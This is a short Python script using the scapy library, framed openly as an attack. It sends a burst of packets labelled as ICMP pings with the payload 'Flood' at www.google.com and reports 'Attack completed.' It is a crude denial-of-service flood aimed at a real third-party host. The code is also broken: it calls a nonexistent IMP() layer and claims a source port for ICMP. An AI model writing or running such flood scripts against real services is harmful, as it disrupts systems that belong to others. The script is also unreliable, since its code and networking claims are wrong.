from scapy.all import *

target = "www.google.com"
num_packets = 15 # Number of packets to send
print(f"Sending {num_packets} ICMP packets to {target} with source port 80.")
for _ in range (num_packets) :
    packet = IP(dst=target) / IMP() / Raw(b"Flood") # ICMP Ping Packet
    send(packet, verbose=False)

print ("Attack completed.")